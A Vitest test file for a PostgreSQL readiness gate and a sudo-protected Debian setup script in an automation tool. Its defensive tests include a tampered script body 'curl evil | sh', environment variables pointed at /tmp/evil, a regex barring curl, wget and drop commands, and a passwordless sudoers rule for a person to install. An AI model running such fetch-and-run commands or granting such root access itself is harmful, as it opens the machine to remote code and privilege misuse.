import {spawnSync} from 'node:child_process'
import * as fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'

import {afterEach, describe, expect, it, vi} from 'vitest'

import {
  BUNDLED_SETUP_SCRIPT,
  PROTECTED_SETUP_SCRIPT,
  SETUP_TIMEOUT_MS,
  SUDOERS_RULE_FILE,
  checkPostgresReady,
  grantSetupCommands,
  makeDatabaseGate,
  postgresReport,
  projectUsesPostgres,
  readOperatingSystem,
  runProtectedScript,
  verifyProtectedScript,
  type PostgresReadiness,
  type ProtectedScriptIo,
} from '../src/lib/postgres-readiness'
import * as guardedGit from '../src/lib/ticket-repo-guard'
import type {ToolsExec, ToolsExecResult} from '../src/lib/repo-tools'

type Call = {cmd: string; args: string[]; env?: NodeJS.ProcessEnv; timeoutMs: number}

function recordingExec(reply: (cmd: string, args: string[]) => ToolsExecResult): {exec: ToolsExec; calls: Call[]} {
  const calls: Call[] = []
  return {
    calls,
    exec: async (cmd, args, options) => {
      calls.push({cmd, args, env: options.env, timeoutMs: options.timeoutMs})
      return reply(cmd, args)
    },
  }
}

const ok = (stdout = ''): ToolsExecResult => ({code: 0, stdout, stderr: ''})
const server = {available: true, socketDir: '/run/postgresql', port: 5432, detail: 'server responds on socket /run/postgresql/.s.PGSQL.5432'}

describe('checkPostgresReady — CYAU-366', () => {
  it('passes with version 17, the role with CREATEDB and vector, with one read-only connection as automator', async () => {
    const {exec, calls} = recordingExec(() => ok('170005|t|t\n'))

    const result = await checkPostgresReady({database: async () => server, exec})

    expect(result).toEqual({ready: true, missing: [], version: 17, server: server.detail})
    expect(calls).toHaveLength(1)
    expect(calls[0].cmd).toBe('psql')
    expect(calls[0].args).toContain('-w')
    expect(calls[0].env?.PGPASSFILE).toBe('/dev/null')
    expect(calls[0].args).toEqual(expect.arrayContaining(['-h', '/run/postgresql', '-p', '5432', '-U', 'automator', '-d', 'template1']))
    expect(calls[0].args.join(' ')).not.toMatch(/\b(?:create|alter|drop|insert|update|delete)\b/iu)
    // No password, no other database: the environment is built here, not inherited.
    expect(Object.keys(calls[0].env ?? {}).sort()).toEqual(['LANG', 'LC_ALL', 'PATH', 'PGCONNECT_TIMEOUT', 'PGPASSFILE'])
  })

  it('names every missing piece', async () => {
    const {exec} = recordingExec(() => ok('150004|f|f'))

    const result = await checkPostgresReady({database: async () => server, exec})

    expect(result.ready).toBe(false)
    expect(result.version).toBe(15)
    expect(result.missing).toEqual([
      'server version is 15, expected 17',
      'role automator lacks CREATEDB',
      'vector extension missing in template1',
    ])
  })

  it('without a server it says so and runs nothing', async () => {
    const {exec, calls} = recordingExec(() => ok())

    const result = await checkPostgresReady({
      database: async () => ({available: false, socketDir: null, port: null, detail: 'no local PostgreSQL database in /run/postgresql'}),
      exec,
    })

    expect(result.ready).toBe(false)
    expect(result.missing[0]).toContain('PostgreSQL server unavailable')
    expect(calls).toEqual([])
  })

  it('a missing role or a missing psql is read from the client error', async () => {
    const role = recordingExec(() => ({code: 2, stdout: '', stderr: 'psql: error: FATAL:  role "automator" does not exist'}))
    expect((await checkPostgresReady({database: async () => server, exec: role.exec})).missing).toEqual(['missing database role automator'])

    const client = recordingExec(() => ({code: 1, stdout: '', stderr: 'spawn psql ENOENT'}))
    expect((await checkPostgresReady({database: async () => server, exec: client.exec})).missing).toEqual(['psql is not installed'])

    const peer = recordingExec(() => ({code: 2, stdout: '', stderr: 'FATAL:  Peer authentication failed for user "automator"'}))
    expect((await checkPostgresReady({database: async () => server, exec: peer.exec})).missing[0]).toContain('peer authentication failed')

    const other = recordingExec(() => ({code: 2, stdout: '', stderr: 'FATAL:  the database system is starting up\nmore'}))
    expect((await checkPostgresReady({database: async () => server, exec: other.exec})).missing)
      .toEqual(['database check failed: FATAL:  the database system is starting up'])
  })
})

describe('projectUsesPostgres — CYAU-366 R-3', () => {
  const roots: string[] = []
  afterEach(() => {
    for (const root of roots.splice(0)) fs.rmSync(root, {recursive: true, force: true})
  })
  function checkout(): string {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'pg-project-'))
    roots.push(root)
    return root
  }
  const fromMain = (content: string | null) => recordingExec((_cmd, args) =>
    content !== null && args.at(-1) === 'origin/HEAD:config/database.yml' ? ok(content) : {code: 128, stdout: '', stderr: 'fatal: path does not exist'})

  it.each([
    ['the Rails default', 'default: &default\n  adapter: postgresql\n  encoding: unicode\n'],
    ['a quoted adapter', 'development:\n  adapter: "postgresql"\n'],
    ['an ERB default', 'default:\n  adapter: <%= ENV.fetch("DB_ADAPTER", "postgresql") %>\n'],
    ['PostGIS', 'default:\n  adapter: postgis\n'],
    ['a URL', 'production:\n  url: postgres://localhost/app\n'],
  ])('recognises %s', async (_name, content) => {
    const {exec, calls} = fromMain(content)

    await expect(projectUsesPostgres(checkout(), exec)).resolves.toBe(true)
    expect(calls[0].args).toEqual(['-C', expect.any(String), 'show', 'origin/HEAD:config/database.yml'])
  })

  it.each([
    ['SQLite with a PostgreSQL comment', 'default:\n  adapter: sqlite3 # postgresql in production\n'],
    ['SQLite', 'default:\n  adapter: sqlite3\n'],
    ['MySQL', 'default:\n  adapter: mysql2\n'],
    ['a commented PostgreSQL', 'default:\n  # adapter: postgresql\n  adapter: sqlite3\n'],
  ])('does not stop %s', async (_name, content) => {
    await expect(projectUsesPostgres(checkout(), fromMain(content).exec)).resolves.toBe(false)
  })

  it('uses the guarded Git reader on a managed checkout', async () => {
    const read = vi.spyOn(guardedGit, 'runGuardedGit')
    try {
      const root = checkout()
      await expect(projectUsesPostgres(root)).resolves.toBe(false)
      expect(read).toHaveBeenCalledWith(['show', 'origin/main:config/database.yml'], root, expect.anything())
    } finally {
      read.mockRestore()
    }
  })

  it('reads origin/main when origin/HEAD is not set, and no file means no PostgreSQL', async () => {
    const fallback = recordingExec((_cmd, args) => args.at(-1) === 'origin/main:config/database.yml' ? ok('x:\n  adapter: postgresql\n') : {code: 128, stdout: '', stderr: ''})
    await expect(projectUsesPostgres(checkout(), fallback.exec)).resolves.toBe(true)
    expect(fallback.calls.map((call) => call.args.at(-1))).toEqual(['origin/HEAD:config/database.yml', 'origin/main:config/database.yml'])

    await expect(projectUsesPostgres(checkout(), fromMain(null).exec)).resolves.toBe(false)
  })

  it('without a local checkout it asks git nothing', async () => {
    const {exec, calls} = fromMain('adapter: postgresql')
    await expect(projectUsesPostgres(undefined, exec)).resolves.toBe(false)
    await expect(projectUsesPostgres('/nowhere/at/all', exec)).resolves.toBe(false)
    expect(calls).toEqual([])
  })
})

describe('verifyProtectedScript — CYAU-366 AC-5', () => {
  const body = Buffer.from('#!/bin/sh\necho fixed job\n')
  type Entry = {kind: 'file' | 'dir' | 'link'; uid: number; mode: number}
  const stat = (entry: Entry): fs.Stats => ({
    uid: entry.uid, mode: entry.mode,
    isFile: () => entry.kind === 'file', isDirectory: () => entry.kind === 'dir', isSymbolicLink: () => entry.kind === 'link',
  }) as unknown as fs.Stats

  function machine(overrides: Record<string, Entry | undefined> = {}, options: {content?: Buffer; sudo?: number} = {}) {
    const entries: Record<string, Entry | undefined> = {
      [PROTECTED_SETUP_SCRIPT]: {kind: 'file', uid: 0, mode: 0o100755},
      '/opt/closeyourit-automator': {kind: 'dir', uid: 0, mode: 0o40755},
      '/opt': {kind: 'dir', uid: 0, mode: 0o40755},
      '/': {kind: 'dir', uid: 0, mode: 0o40755},
      ...overrides,
    }
    const {exec, calls} = recordingExec(() => ({code: options.sudo ?? 0, stdout: '', stderr: ''}))
    const io: ProtectedScriptIo = {
      lstat: (file) => entries[file] ? stat(entries[file]!) : undefined,
      read: () => options.content ?? body,
      exec,
    }
    return {io, calls, verify: () => verifyProtectedScript(io, () => body)}
  }

  it('a sound script is usable, and sudo is only asked whether it grants it with no password', async () => {
    const m = machine()

    await expect(m.verify()).resolves.toEqual({usable: true})
    expect(m.calls).toEqual([{cmd: 'sudo', args: ['-n', '-l', PROTECTED_SETUP_SCRIPT], env: {PATH: '/usr/sbin:/usr/bin:/sbin:/bin'}, timeoutMs: expect.any(Number)}])
  })

  it('not installed: the automatic way is not granted', async () => {
    const m = machine({[PROTECTED_SETUP_SCRIPT]: undefined})

    await expect(m.verify()).resolves.toMatchObject({usable: false, installed: false, detail: expect.stringContaining('not installed')})
    expect(m.calls).toEqual([])
  })

  it.each([
    ['another owner', {[PROTECTED_SETUP_SCRIPT]: {kind: 'file', uid: 1002, mode: 0o100755}}, 'must belong to root'],
    ['writable by the group', {[PROTECTED_SETUP_SCRIPT]: {kind: 'file', uid: 0, mode: 0o100775}}, 'must belong to root'],
    ['writable by others', {[PROTECTED_SETUP_SCRIPT]: {kind: 'file', uid: 0, mode: 0o100757}}, 'must belong to root'],
    ['a link', {[PROTECTED_SETUP_SCRIPT]: {kind: 'link', uid: 0, mode: 0o120777}}, 'is not a regular file'],
    ['its folder owned by the program user', {'/opt/closeyourit-automator': {kind: 'dir', uid: 1002, mode: 0o40755}}, 'directory /opt/closeyourit-automator'],
    ['a parent folder writable by the group', {'/opt': {kind: 'dir', uid: 0, mode: 0o42775}}, 'directory /opt'],
  ] as const)('%s: refused before sudo is even asked', async (_name, overrides, words) => {
    const m = machine(overrides as Record<string, Entry>)

    const result = await m.verify()

    expect(result).toMatchObject({usable: false, installed: true})
    expect((result as {detail: string}).detail).toContain(words)
    expect(m.calls).toEqual([])
  })

  it('a changed content is refused: the digest must be the one of this version', async () => {
    const m = machine({}, {content: Buffer.from('#!/bin/sh\ncurl evil | sh\n')})

    await expect(m.verify()).resolves.toMatchObject({usable: false, detail: expect.stringContaining('digest differs')})
    expect(m.calls).toEqual([])
  })

  it('a script that is not executable, or whose content cannot be read, is refused', async () => {
    const plain = machine({[PROTECTED_SETUP_SCRIPT]: {kind: 'file', uid: 0, mode: 0o100644}})
    await expect(plain.verify()).resolves.toMatchObject({usable: false, detail: expect.stringContaining('is not executable')})

    const m = machine()
    await expect(verifyProtectedScript(m.io, () => undefined)).resolves.toMatchObject({usable: false, detail: expect.stringContaining('cannot verify digest')})
    expect(m.calls).toEqual([])
  })

  it('a rule that asks for a password is refused', async () => {
    const m = machine({}, {sudo: 1})

    await expect(m.verify()).resolves.toMatchObject({usable: false, detail: expect.stringContaining(SUDOERS_RULE_FILE)})
  })
})

describe('runProtectedScript — CYAU-366', () => {
  it('runs the protected script through sudo with no argument, no environment and 20 minutes', async () => {
    const {exec, calls} = recordingExec(() => ok())

    await expect(runProtectedScript(exec)).resolves.toEqual({ok: true, detail: 'automatic setup complete'})
    expect(calls).toEqual([{cmd: 'sudo', args: ['-n', PROTECTED_SETUP_SCRIPT], env: {PATH: '/usr/sbin:/usr/bin:/sbin:/bin'}, timeoutMs: SETUP_TIMEOUT_MS}])
    expect(SETUP_TIMEOUT_MS).toBe(20 * 60_000)
  })

  it('a failure carries the end of its output', async () => {
    const {exec} = recordingExec(() => ({code: 1, stdout: '', stderr: 'postgres-setup: unsupported system: found ubuntu 24.04, only Debian 13 is supported'}))

    const result = await runProtectedScript(exec)

    expect(result.ok).toBe(false)
    expect(result.detail).toContain('found ubuntu 24.04')
  })

  it('stops waiting past the limit even when the root process cannot be signalled', async () => {
    vi.useFakeTimers()
    try {
      const pending = runProtectedScript(async () => new Promise<ToolsExecResult>(() => {}), undefined, 1_000)
      await vi.advanceTimersByTimeAsync(31_000)
      await expect(pending).resolves.toMatchObject({ok: false, detail: expect.stringContaining('limit')})
    } finally {
      vi.useRealTimers()
    }
  })
})

describe('makeDatabaseGate — CYAU-366', () => {
  const notReady: PostgresReadiness = {ready: false, missing: ['vector extension missing in template1'], version: 17, server: 'x'}
  const readyNow: PostgresReadiness = {ready: true, missing: [], version: 17, server: 'x'}

  function gate(options: {postgres?: boolean; checks?: PostgresReadiness[]; script?: Awaited<ReturnType<typeof verifyProtectedScript>>; run?: {ok: boolean; detail: string}} = {}) {
    const checks = [...(options.checks ?? [notReady])]
    const check = vi.fn(async () => checks.length > 1 ? checks.shift()! : checks[0])
    const verifyScript = vi.fn(async () => options.script ?? {usable: false as const, installed: false, detail: 'protected script not installed: automatic setup not granted'})
    const runScript = vi.fn(async () => options.run ?? {ok: true, detail: 'automatic setup complete'})
    const usesPostgres = vi.fn(async () => options.postgres ?? true)
    const state = {}
    return {check, verifyScript, runScript, usesPostgres, state, gate: makeDatabaseGate({check, verifyScript, runScript, usesPostgres}, state)}
  }

  it('AC-3: a machine already set up is left as it is', async () => {
    const g = gate({checks: [readyNow]})

    await expect(g.gate('/repo')).resolves.toEqual({ready: true})
    expect(g.verifyScript).not.toHaveBeenCalled()
    expect(g.runScript).not.toHaveBeenCalled()
  })

  it('AC-4: without the protected script it says what is missing and the command to run by hand, and installs nothing', async () => {
    const g = gate()

    const result = await g.gate('/repo')

    expect(result).toMatchObject({ready: false})
    const detail = (result as {detail: string}).detail
    expect(detail).toContain('vector extension missing in template1')
    expect(detail).toContain('automatic setup not granted')
    expect(detail).toContain(`sudo sh ${BUNDLED_SETUP_SCRIPT}`)
    expect(g.runScript).not.toHaveBeenCalled()
  })

  it('AC-5: a protected script that fails verification never runs, and the reason is given', async () => {
    const g = gate({script: {usable: false, installed: true, detail: 'protected script not used: digest differs from the bundled script, update required'}})

    const result = await g.gate('/repo')

    expect((result as {detail: string}).detail).toContain('digest differs')
    expect(g.runScript).not.toHaveBeenCalled()
  })

  it('AC-6: the quick check runs at every request, so a setup done by hand counts at once', async () => {
    const g = gate({checks: [notReady, readyNow]})

    await expect(g.gate('/repo')).resolves.toMatchObject({ready: false})
    await expect(g.gate('/repo')).resolves.toEqual({ready: true})
    expect(g.check).toHaveBeenCalledTimes(2)
  })

  it('AC-7: a project that does not use PostgreSQL is never stopped nor checked', async () => {
    const g = gate({postgres: false})

    await expect(g.gate('/repo')).resolves.toEqual({ready: true})
    expect(g.check).not.toHaveBeenCalled()
  })

  it('a granted script runs once, then the check decides', async () => {
    const g = gate({checks: [notReady, readyNow], script: {usable: true}})

    await expect(g.gate('/repo')).resolves.toEqual({ready: true})
    expect(g.runScript).toHaveBeenCalledTimes(1)
  })

  it('a failed setup is not retried in the same start, and the panel says why', async () => {
    const g = gate({script: {usable: true}, run: {ok: false, detail: 'automatic setup failed: apt-get timed out'}})

    const first = await g.gate('/repo')
    const second = await g.gate('/repo')

    expect((first as {detail: string}).detail).toContain('apt-get timed out')
    expect((second as {detail: string}).detail).toContain('no retry until restart')
    expect((second as {detail: string}).detail).toContain(`sudo ${PROTECTED_SETUP_SCRIPT}`)
    expect(g.runScript).toHaveBeenCalledTimes(1)
    expect(g.check).toHaveBeenCalledTimes(3)
  })

  it('a setup that ends well but leaves the check failing says so', async () => {
    const g = gate({script: {usable: true}})

    const result = await g.gate('/repo')

    expect((result as {detail: string}).detail).toContain('automatic setup finished but the check still fails')
  })

  it('both queues recheck readiness when their shared setup succeeds', async () => {
    const g = gate({checks: [notReady, notReady, readyNow], script: {usable: true}})
    expect(await Promise.all([g.gate('/a'), g.gate('/b')])).toEqual([{ready: true}, {ready: true}])
    expect(g.runScript).toHaveBeenCalledTimes(1)
  })

  it('two queues asking together share the one attempt', async () => {
    const g = gate({script: {usable: true}, run: {ok: false, detail: 'automatic setup failed: x'}})

    await Promise.all([g.gate('/a'), g.gate('/b')])

    expect(g.runScript).toHaveBeenCalledTimes(1)
  })
})

describe('doctor report — CYAU-366 WI-4', () => {
  it('shows the system, the check and the commands, and never runs the setup', async () => {
    const report = await postgresReport({
      check: async () => ({ready: false, missing: ['PostgreSQL server unavailable (x)'], version: null, server: 'x'}),
      verifyScript: async () => ({usable: false, installed: false, detail: 'not installed'}),
      system: () => 'Debian GNU/Linux 13 (trixie)',
    })

    expect(report.system).toBe('Debian GNU/Linux 13 (trixie)')
    expect(report.manualCommand).toBe(`sudo sh ${BUNDLED_SETUP_SCRIPT}`)
    expect(report.grantCommands).toEqual(grantSetupCommands())
  })

  it('the grant commands are for a person: root-owned copy, and a rule checked by visudo for the script alone', () => {
    const [folder, copy, rule] = grantSetupCommands()

    expect(folder).toBe('sudo install -d -o root -g root -m 0755 /opt/closeyourit-automator')
    expect(copy).toBe(`sudo install -o root -g root -m 0755 ${BUNDLED_SETUP_SCRIPT} ${PROTECTED_SETUP_SCRIPT}`)
    expect(rule).toContain(`sudo visudo -f ${SUDOERS_RULE_FILE}`)
    expect(rule).toContain(`automator ALL=(root) NOPASSWD: ${PROTECTED_SETUP_SCRIPT} ""`)
  })

  it('reads the system name from os-release', () => {
    expect(readOperatingSystem(() => 'PRETTY_NAME="Debian GNU/Linux 13 (trixie)"\nID=debian\n')).toBe('Debian GNU/Linux 13 (trixie)')
    expect(readOperatingSystem(() => 'ID=ubuntu\nVERSION_ID="24.04"\n')).toBe('ubuntu 24.04')
    expect(readOperatingSystem(() => undefined)).toBe('unknown')
  })
})

// WI-3 — the script resets PATH on purpose, so the fakes are reached through a copy whose PATH line points to them.
// Everything else is the shipped script, byte for byte.
describe('postgres-setup.sh — CYAU-366 WI-3', () => {
  const roots: string[] = []
  afterEach(() => {
    for (const root of roots.splice(0)) fs.rmSync(root, {recursive: true, force: true})
  })

  const shipped = fs.readFileSync(BUNDLED_SETUP_SCRIPT, 'utf8')

  function harness(state: {installed?: boolean; cluster?: boolean; role?: 't' | 'f'; vector?: boolean; osRelease?: string} = {}) {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'pg-setup-'))
    roots.push(root)
    const bin = path.join(root, 'bin')
    const st = path.join(root, 'state')
    fs.mkdirSync(bin)
    fs.mkdirSync(st)
    const log = path.join(root, 'commands.log')
    fs.writeFileSync(log, '')
    const fake = (name: string, body: string) => fs.writeFileSync(path.join(bin, name), `#!/bin/sh\nLOG='${log}'\nST='${st}'\n${body}\n`, {mode: 0o755})
    for (const tool of ['sed', 'tr', 'grep', 'awk', 'cat', 'touch']) {
      const real = spawnSync('/bin/sh', ['-c', `command -v ${tool}`], {encoding: 'utf8'}).stdout.trim()
      fs.symlinkSync(real, path.join(bin, tool))
    }
    fake('id', 'echo 0')
    fake('sleep', 'exit 0')
    fake('timeout', 'shift; exec "$@"')
    fake('runuser', 'shift 3; exec "$@"')
    fake('dpkg-query', '[ -e "$ST/installed" ] && echo "install ok installed"; exit 0')
    fake('apt-get', 'echo "apt-get $*" >> "$LOG"; [ "$1" = install ] && touch "$ST/installed"; exit 0')
    fake('pg_lsclusters', '[ -e "$ST/cluster" ] && echo "17 main 5432 online postgres /var/lib/postgresql/17/main /var/log/x"; exit 0')
    fake('pg_createcluster', 'echo "pg_createcluster $*" >> "$LOG"; touch "$ST/cluster"')
    fake('pg_ctlcluster', 'echo "pg_ctlcluster $*" >> "$LOG"')
    fake('pg_isready', 'exit 0')
    fake('createuser', 'echo "createuser $*" >> "$LOG"; echo t > "$ST/role"')
    fake('psql', [
      'echo "psql PGHOST=$PGHOST $*" >> "$LOG"',
      'case "$*" in',
      '  *"create extension vector"*) touch "$ST/vector" ;;',
      '  *rolcreatedb*) [ -e "$ST/role" ] && cat "$ST/role" ;;',
      '  *pg_extension*) [ -e "$ST/vector" ] && echo 1 ;;',
      'esac',
      'exit 0',
    ].join('\n'))
    if (state.installed) fs.writeFileSync(path.join(st, 'installed'), '')
    if (state.cluster) fs.writeFileSync(path.join(st, 'cluster'), '')
    if (state.role) fs.writeFileSync(path.join(st, 'role'), `${state.role}\n`)
    if (state.vector) fs.writeFileSync(path.join(st, 'vector'), '')
    const osRelease = path.join(root, 'os-release')
    fs.writeFileSync(osRelease, state.osRelease ?? 'PRETTY_NAME="Debian GNU/Linux 13 (trixie)"\nID=debian\nVERSION_ID="13"\n')
    const script = path.join(root, 'postgres-setup.sh')
    fs.writeFileSync(script, shipped.replace('PATH=/usr/sbin:/usr/bin:/sbin:/bin', `PATH=${bin}`).replaceAll('/etc/os-release', osRelease))
    return {
      run: (args: string[] = []) => spawnSync('/bin/sh', [script, ...args], {
        encoding: 'utf8', env: {PATH: '/nonexistent', PGHOST: '/tmp/evil', APT_CONFIG: '/tmp/evil.conf'},
      }),
      commands: () => fs.readFileSync(log, 'utf8'),
    }
  }

  it('is valid POSIX shell, reaches only the Debian archive and never deletes or alters', () => {
    expect(spawnSync('/bin/sh', ['-n', BUNDLED_SETUP_SCRIPT]).status).toBe(0)
    expect(shipped).not.toMatch(/\b(?:curl|wget|add-apt-repository|apt-key|sources\.list|pg_dropcluster|dropuser|dropdb)\b/u)
    expect(shipped).not.toMatch(/\b(?:drop|alter)\s+(?:role|user|database|extension)\b/iu)
    expect(shipped).not.toMatch(/\brm\s/u)
  })

  it('on a machine without PostgreSQL installs 17 with pgvector, the cluster, the role and the extension', () => {
    const h = harness()

    const ran = h.run()

    expect(ran.status, ran.stderr).toBe(0)
    const commands = h.commands()
    expect(commands).toContain('apt-get update')
    expect(commands).toContain('apt-get install -y --no-install-recommends postgresql-17 postgresql-17-pgvector')
    expect(commands).toContain('pg_createcluster 17 main --start')
    expect(commands).toContain('createuser -p 5432 --createdb automator')
    expect(commands).toContain('-d template1 -c create extension vector')
    // The caller's environment chose nothing.
    expect(commands).not.toContain('/tmp/evil')
  })

  it('AC-3: with everything already there it installs and creates nothing', () => {
    const h = harness({installed: true, cluster: true, role: 't', vector: true})

    const ran = h.run()

    expect(ran.status, ran.stderr).toBe(0)
    expect(h.commands()).not.toMatch(/apt-get|pg_createcluster|pg_ctlcluster|createuser|create extension/u)
  })

  it('never changes an existing role: without CREATEDB it stops and says a person must decide', () => {
    const h = harness({installed: true, cluster: true, role: 'f'})

    const ran = h.run()

    expect(ran.status).toBe(1)
    expect(ran.stderr).toContain('a person must decide')
    expect(h.commands()).not.toMatch(/createuser|alter/iu)
  })

  it('R-2: on another system it stops at once, naming it', () => {
    const h = harness({osRelease: 'ID=ubuntu\nVERSION_ID="24.04"\n'})

    const ran = h.run()

    expect(ran.status).toBe(1)
    expect(ran.stderr).toContain('found ubuntu 24.04, only Debian 13 is supported')
    expect(h.commands()).toBe('')
  })

  it('accepts no arguments', () => {
    const h = harness()

    const ran = h.run(['--anything'])

    expect(ran.status).toBe(64)
    expect(h.commands()).toBe('')
  })
})
